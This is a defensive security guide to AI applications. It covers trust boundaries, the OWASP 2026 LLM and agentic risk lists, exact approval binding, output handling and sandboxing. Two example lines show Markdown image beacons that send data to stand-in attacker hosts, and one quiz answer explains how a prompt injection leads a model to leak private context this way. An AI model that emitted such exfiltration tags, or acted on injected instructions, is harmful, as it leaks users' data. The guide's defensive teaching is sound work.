---
title: "Securing AI Applications: OWASP 2026, Trust Boundaries, Sandboxes, and Tool Authority"
created: 2026-01-11
modified: 2026-12-26
sources_checked: 2026-12-26
type: guide
status: published
lang: en
tags:
  - topic/ai-ml
  - topic/security
  - type/guide
  - level/advanced
prerequisites:
  - "../01-foundations/llm-fundamentals.md"
  - "../02-core-skills/ai-api-integration.md"
  - "../../300-systems/security/security-fundamentals.md"
related:
  - "../02-core-skills/prompt-engineering-masterclass.md"
  - "../03-advanced/ai-agents-advanced.md"
  - "../05-production/ai-devops-deployment.md"
  - "../05-production/ai-observability-monitoring.md"
  - "../03-advanced/mcp-model-context-protocol.md"
  - "../../300-systems/security/security-overview.md"
primary_sources:
  - title: "OWASP — Top 10 for LLM Applications (2026)"
    url: https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/
    accessed: 2026-12-26
  - title: "OWASP — Top 10 for Agentic Applications (2026, ASI01–ASI10)"
    url: https://genai.owasp.org/
    accessed: 2026-12-26
  - title: "NIST — AI Risk Management Framework (AI RMF)"
    url: https://www.nist.gov/itl/ai-risk-management-framework
    accessed: 2026-12-26
  - title: "Saltzer & Schroeder — The Protection of Information in Computer Systems"
    url: https://web.mit.edu/Saltzer/www/publications/protection/Basic.html
    accessed: 2026-12-26
  - title: "OWASP — SQL Injection & SSRF Prevention Cheat Sheets"
    url: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
    accessed: 2026-12-26
---

# Securing AI Applications: OWASP 2026, Trust Boundaries, Sandboxes, and Tool Authority

Securing an AI application starts from one architectural law: **the language model has ZERO execution authority.** User prompts, retrieved documents, web pages, emails, and MCP tool outputs all live in the **Untrusted Data Plane**. Because natural language has no universal SQL-style escaping against **[prompt injection](../ai-glossary.md#prompt-injection-direct--indirect)**, your system must stay safe even when an attacker successfully tricks the model into proposing an unauthorized action—by enforcing identity, authorization, approval binding, output encoding, and OS/microVM sandboxing outside the model.

Read [Security Fundamentals](../../300-systems/security/security-fundamentals.md) for classic least-privilege and complete-mediation principles ([Saltzer & Schroeder](https://web.mit.edu/Saltzer/www/publications/protection/Basic.html)).

![Defense-in-Depth Production AI Architecture: Security, Kubernetes DRA & OTel GenAI](../figures/production-ai-defense-and-otel.svg)

---

## 1. Drawing the Four Trust Boundaries

Every AI architecture separates four planes (shown in the figure above):
1. **Untrusted Data Plane (Red):** User text, uploaded PDFs/images, RAG passages, web fetches, MCP tool descriptions, and raw tool outputs.
2. **Trusted Application Control Plane (Green):** Server-derived authentication (`AuthN`), role/tenant authorization (`AuthZ`), pre-retrieval ACL filters, exact approval binding, budget ledgers, and destination-specific output encoders.
3. **Probabilistic Model Boundary:** Reads curated context and emits prose or *proposed* tool calls—never owns credentials, DB handles, or shell permissions.
4. **Isolated Execution & Sandboxes (Indigo):** Executes only allowlisted operations inside least-privilege sandboxes (**macOS Seatbelt**, **Linux `bubblewrap` + `seccomp-bpf`**, **gVisor** userspace kernel, or **Firecracker** microVMs) with unrelated secrets kept outside the sandbox.

---

## 2. OWASP 2026 Threat Maps: LLM Top 10 & Agentic Top 10 (ASI01–ASI10)

As verified on **2026-12-26**, the [OWASP GenAI Security Project](https://genai.owasp.org/) publishes two complementary production review maps:

### A. OWASP Top 10 for LLM Applications (2026) ([official hub](https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/))
Elevates **Excessive Agency** to LLM03 and broadens *System Prompt Leakage* into **Hidden Context Exposure** (LLM08 — covering skills, memory, retrieved chunks, and tool schemas):
- **LLM01 Prompt Injection** (direct user + indirect via web/docs/tools)
- **LLM02 Sensitive Information Disclosure** (cross-tenant leaks, PII in traces/caches)
- **LLM03 Excessive Agency** (over-broad tools, permissions, or unapproved autonomy)
- **LLM04 Supply Chain** (poisoned weights, unverified MCP servers, compromised packages)
- **LLM05 Data and Model Poisoning** (corrupted corpora, RAG docs, or fine-tuning sets)
- **LLM06 Unbounded Consumption** (token/loop/tool DoS & wallet exhaustion)
- **LLM07 Misinformation** (hallucinated facts, citations, or invented APIs)
- **LLM08 Hidden Context Exposure** (leaked prompts, skills, memory, or hidden docs—never place secrets in system prompts!)
- **LLM09 Vector and Embedding Weaknesses** (cross-tenant RAG/cache leaks, poisoned chunks, or embedding exploitation)
- **LLM10 Improper Output Handling** (unvalidated or unencoded model output passed to SQL, HTML/Markdown, shell, or SSRF sinks—mitigated in Section 4 below)

### B. OWASP Top 10 for Agentic Applications (2026, ASI01–ASI10)
Maps threats unique to autonomous tool-using loops:

| ID | Agentic Risk | Mandatory Architectural Countermeasure |
|---|---|---|
| **ASI01** | **Agent Goal Hijack** | Isolate untrusted data; validate actions against explicit user intent & allowlists |
| **ASI02** | **Tool Misuse & Exploitation** | Narrow typed tools, domain checks, and deterministic `PreToolUse` hooks |
| **ASI03** | **Identity & Privilege Abuse** | Server-derived identity, RFC 8707 OAuth resource indicators, no token passthrough |
| **ASI04** | **Agentic Supply Chain** | Pin & hash MCP manifests, skills, and container digests (SLSA provenance) |
| **ASI05** | **Unexpected Code Execution (RCE)** | OS / gVisor / Firecracker microVM sandboxing; never `eval` model text |
| **ASI06** | **Memory & Context Poisoning** | Tenant-scoped memory with provenance, expiry, and no elevation to system authority |
| **ASI07** | **Insecure Inter-Agent Communication** | Never treat another agent's handoff message as user authorization |
| **ASI08** | **Cascading Failures** | Hard turn/call/cost/time budgets, circuit breakers, and explicit unknown states |
| **ASI09** | **Human-Agent Trust Exploitation** | Bind human approvals to exact parameters, resource revision, and short expiry |
| **ASI10** | **Rogue Agents** | Kill switches, capability revocation, and immutable external audit logs |

---

## 3. Enforcing Exact Action Authority (Hands-On Authorization Lab)

Never trust a model-emitted field like `approved: true` or `tenant_id: "org-a"`. Bind every sensitive approval in server-side state to `(actor, tenant, resource_id, resource_revision, operation, exact_amount_and_currency, expires_at)` and re-verify current role revocation right before committing!

Run [`400-ai-ml/examples/action_authorization_lab.py`](../examples/action_authorization_lab.py) and its 8 security contract tests from the vault root:

```sh
python3 400-ai-ml/examples/action_authorization_lab.py
python3 -m unittest discover -s 400-ai-ml/examples -p 'test_action_authorization_lab.py' -v
```

The lab rejects modified refund amounts (even within the order's remaining balance!), cross-tenant lookups, revoked actor roles, stale order revisions, actor swaps, expired approvals, and Python booleans masquerading as integer currency units (`isinstance(True, int)`!).

---

## 4. Sink-Specific Output Handling & Sandboxing

Treat generated output as **untrusted data** at every downstream interpreter:
- **SQL:** Parameterized queries + strict table/column allowlists ([OWASP SQL Injection Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)).
- **Web / Markdown:** Context-aware HTML escaping; block `javascript:` URLs and unintended external image beacons that exfiltrate context via query strings (`![](https://evil.test/leak?secret=...)`).
- **HTTP Fetchers (SSRF):** Enforce destination allowlists, resolve DNS *before* connecting, block private/metadata IP ranges (`169.254.169.254`, `10.0.0.0/8`, `127.0.0.1`), and re-validate every HTTP redirect ([OWASP SSRF Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)).
- **Code Execution:** Run untrusted code only in hardened isolation—**gVisor** (userspace application kernel intercepting syscalls) or **Firecracker microVMs** (dedicated guest kernel + hardware virtualization)—with restricted egress and zero cloud metadata/credential exposure.
- **RAG, Embeddings & Caches:** Filter permissions *before* retrieval, reranking, and caching; delete vectors, summaries, and caches whenever source records are revoked ([AI Data Preparation](../06-specialized/ai-data-preparation.md)).

---

## Where This Breaks

- **Relying solely on a prompt-injection classifier:** Second-model guardrails are probabilistic—they miss novel phrasing and falsely block benign security discussions. Use them only as an extra telemetry/defense layer behind deterministic AuthZ and sandboxes.
- **Checking permissions only at session start:** Roles get revoked and documents change mid-session; enforce complete mediation at the moment of data read or write commit.
- **Placing credentials inside system prompts or sandbox env:** Any secret inside the model's context or subprocess environment must be assumed extractable.

---

## Check Your Understanding

<details>
<summary>1. Why does wrapping retrieved text in XML tags like `<untrusted_doc>...</untrusted_doc>` fail as a security boundary?</summary>

Unlike SQL parameterization (which separates values from syntax at the parser level), an LLM processes both system instructions and XML-wrapped text through the same attention mechanism. Delimiters help the model distinguish roles, but cannot prevent indirect prompt injection from steering tool proposals.

</details>

<details>
<summary>2. A user approved a $7.00 refund, and the agent later proposes a $17.00 refund on the same $20.00 order. Why must the backend reject it?</summary>

Human approvals must bind cryptographically or transactionally to the exact action parameters (target, amount, currency, revision, actor, and expiry). Changing any parameter invalidates the prior approval and requires fresh consent.

</details>

<details>
<summary>3. How can a Markdown chat UI leak private retrieved context even when the agent has zero write tools?</summary>

An indirect prompt injection can instruct the model to emit a Markdown image tag whose URL query string encodes private data (`![x](https://attacker.example/log?d=...)`). If the browser automatically fetches external images, the user's browser exfiltrates the secret. Enforce strict Content Security Policy (CSP) and disable arbitrary external image loads in chat renderers.

</details>

---

## Sources and Further Reading

- **[OWASP Top 10 for LLM Applications (2026)](https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/) & [OWASP GenAI / Agentic Hub](https://genai.owasp.org/):** Authoritative 2026 threat taxonomies for LLMs and autonomous agents (`ASI01–ASI10`).
- **[NIST AI RMF](https://www.nist.gov/itl/ai-risk-management-framework) & [Saltzer & Schroeder](https://web.mit.edu/Saltzer/www/publications/protection/Basic.html):** Foundational risk governance and least-privilege computer security principles.
- **Next in this curriculum:** Enforce release integrity and CI/CD security in [Delivering AI Services](ai-devops-deployment.md) and monitor security events in [AI Observability & Monitoring](ai-observability-monitoring.md).
